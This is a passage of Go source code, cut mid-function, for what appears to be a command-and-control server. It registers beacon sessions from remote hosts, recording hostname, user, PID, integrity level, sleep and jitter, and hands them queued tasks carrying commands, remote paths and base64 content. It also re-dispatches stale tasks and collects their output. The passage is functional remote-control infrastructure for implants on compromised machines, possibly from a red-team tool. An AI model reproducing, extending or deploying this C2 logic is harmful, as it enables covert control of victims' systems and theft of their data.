		Hostname:    truncateNativeField(firstNonEmpty(body.Name, body.Hostname), 255),
		Username:    truncateNativeField(body.Username, 255),
		IP:          truncateNativeField(body.IP, 128),
		OS:          truncateNativeField(body.OS, 64),
		Arch:        truncateNativeField(body.Arch, 64),
		PID:         body.PID,
		Integrity:   truncateNativeField(body.Integrity, 32),
		Status:      "active",
		Sleep:       profile.Sleep,
		Jitter:      profile.Jitter,
		FirstSeen:   now,
		LastCheckin: now,
		Metadata:    body.Metadata,
	}
	token := nativeRandom("bt_", 24)
	sess.TokenHash = hashNativeToken(token)
	st.Sessions[sess.ID] = sess
	if err := s.saveNativeStateLocked(st); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{
		"ok":            true,
		"session_id":    sess.ID,
		"session_token": token,
		"profile_id":    profile.ID,
		"sleep":         sess.Sleep,
		"jitter":        sess.Jitter,
		"server_time":   now,
	})
}

func firstNonEmpty(vals ...string) string {
	for _, v := range vals {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func (s *Server) nativeAuthSessionLocked(st *nativeC2State, id string, r *http.Request) (*nativeSession, bool) {
	sess, ok := st.Sessions[id]
	if !ok {
		return nil, false
	}
	token := nativeBearer(r)
	if token == "" || !constantTimeEqual(sess.TokenHash, hashNativeToken(token)) {
		return nil, false
	}
	return sess, true
}

func (s *Server) nxBeaconCheckin(w http.ResponseWriter, r *http.Request) {
	sessionID := r.PathValue("session")
	var body struct {
		Hostname  string         `json:"hostname"`
		Username  string         `json:"username"`
		IP        string         `json:"ip"`
		OS        string         `json:"os"`
		Arch      string         `json:"arch"`
		PID       int            `json:"pid"`
		Integrity string         `json:"integrity"`
		Metadata  map[string]any `json:"metadata"`
	}
	if r.Body != nil {
		_ = json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&body)
	}
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	s.syncNativeTasksLocked(st)
	sess, ok := s.nativeAuthSessionLocked(st, sessionID, r)
	if !ok {
		writeErr(w, 401, "invalid session token")
		return
	}
	if sess.Status != "active" {
		writeJSON(w, 410, map[string]any{"ok": false, "error": "session revoked", "status": sess.Status})
		return
	}
	now := time.Now().Unix()
	sess.LastCheckin = now
	if body.Hostname != "" {
		sess.Hostname = truncateNativeField(body.Hostname, 255)
	}
	if body.Username != "" {
		sess.Username = truncateNativeField(body.Username, 255)
	}
	if body.IP != "" {
		sess.IP = truncateNativeField(body.IP, 128)
	}
	if body.OS != "" {
		sess.OS = truncateNativeField(body.OS, 64)
	}
	if body.Arch != "" {
		sess.Arch = truncateNativeField(body.Arch, 64)
	}
	if body.PID != 0 {
		sess.PID = body.PID
	}
	if body.Integrity != "" {
		sess.Integrity = truncateNativeField(body.Integrity, 32)
	}
	if body.Metadata != nil {
		sess.Metadata = body.Metadata
	}
	// Dispatch queued tasks, and re-dispatch inflight tasks whose beacon is
	// still alive but did not report a result (e.g. server restart).
	staleAfter := int64(120)
	if int64(sess.Sleep*3) > staleAfter {
		staleAfter = int64(sess.Sleep * 3)
	}
	ids := make([]string, 0, len(st.Tasks))
	for id := range st.Tasks {
		ids = append(ids, id)
	}
	sort.Strings(ids)
	tasks := make([]nativeWireTask, 0)
	for _, id := range ids {
		t := st.Tasks[id]
		if t.SessionID != sess.ID {
			continue
		}
		dispatch := false
		switch t.Status {
		case "queued":
			dispatch = true
		case "dispatched":
			if now-t.DispatchedAt >= staleAfter {
				dispatch = true
			}
		}
		if !dispatch {
			continue
		}
		if t.Status == "queued" {
			t.DispatchedAt = now
			t.Status = "dispatched"
		} else {
			t.DispatchedAt = now
		}
		tasks = append(tasks, nativeWireTask{
			ID:         t.ID,
			SessionID:  t.SessionID,
			Kind:       t.Kind,
			Command:    t.Command,
			Remote:     t.Remote,
			ContentB64: t.ContentB64,
		})
	}
	if err := s.saveNativeStateLocked(st); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{
		"ok":          true,
		"tasks":       tasks,
		"sleep":       sess.Sleep,
		"jitter":      sess.Jitter,
		"server_time": now,
	})
}

func (s *Server) nxBeaconResult(w http.ResponseWriter, r *http.Request) {
	sessionID := r.PathValue("session")
	var res nativeTaskResult
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, nativeC2MaxOutput+(2<<20))).Decode(&res); err != nil {
		writeErr(w, 400, "invalid JSON or result too large")
		return
	}
	if strings.TrimSpace(res.TaskID) == "" {
		writeErr(w, 400, "task_id is required")
		return
	}
	res.SessionID = sessionID
	if res.CompletedAt == 0 {
		res.CompletedAt = time.Now().Unix()
	}
	if len(res.Output) > nativeC2MaxOutput {
		res.Output = res.Output[:nativeC2MaxOutput]
	}
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	s.syncNativeTasksLocked(st)
	sess, ok := s.nativeAuthSessionLocked(st, sessionID, r)
	if !ok {
		writeErr(w, 401, "invalid session token")
		return
	}
	task, ok := st.Tasks[res.TaskID]
	if !ok || task.SessionID != sess.ID {
		writeErr(w, 404, "task not found for this session")
		return
	}
	if task.Status == "completed" || task.Status == "failed" {
		writeJSON(w, 200, map[string]any{"ok": true, "duplicate": true})
		return
	}
	if err := writeJSONAtomic(s.nativeResultPath(res.TaskID), res); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	s.applyNativeResultLocked(st, task, &res)
	sess.LastCheckin = time.Now().Unix()
	if err := s.saveNativeStateLocked(st); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

func nativeInt64(v any) int64 {
	switch x := v.(type) {
	case int64:
		return x
	case int:
		return int64(x)
	case float64:
		return int64(x)
	case string:
		n, _ := strconv.ParseInt(x, 10, 64)
		return n
	}
	return 0
}

func (s *Server) nativeSummary() (map[string]any, error) {
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		return nil, err
	}
	s.syncNativeTasksLocked(st)
	_ = s.saveNativeStateLocked(st)
	active, queued, dispatched := 0, 0, 0
	for _, sess := range st.Sessions {
		if sess.Status == "active" {
			active++
		}
	}
	for _, t := range st.Tasks {
		switch t.Status {
		case "queued":
			queued++
		case "dispatched":
			dispatched++
		}
	}
	return map[string]any{
		"profiles":         len(st.Profiles),
		"sessions_active":  active,
		"sessions_total":   len(st.Sessions),
		"tasks_queued":     queued,
		"tasks_dispatched": dispatched,
		"tasks_total":      len(st.Tasks),
	}, nil
}

func (s *Server) nativeSessionsList() ([]map[string]any, error) {
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		return nil, err
	}
	s.syncNativeTasksLocked(st)
	_ = s.saveNativeStateLocked(st)
	out := make([]map[string]any, 0)
	for _, sess := range st.Sessions {
		if sess.Status != "active" {
			continue
		}
		out = append(out, s.nativeSessionPublic(sess))
	}
	sort.Slice(out, func(i, j int) bool {
		ai := nativeInt64(out[i]["last_checkin"])
		aj := nativeInt64(out[j]["last_checkin"])
		if ai == aj {
			return fmt.Sprint(out[i]["id"]) < fmt.Sprint(out[j]["id"])
		}
		return ai > aj
	})
	return out, nil
}
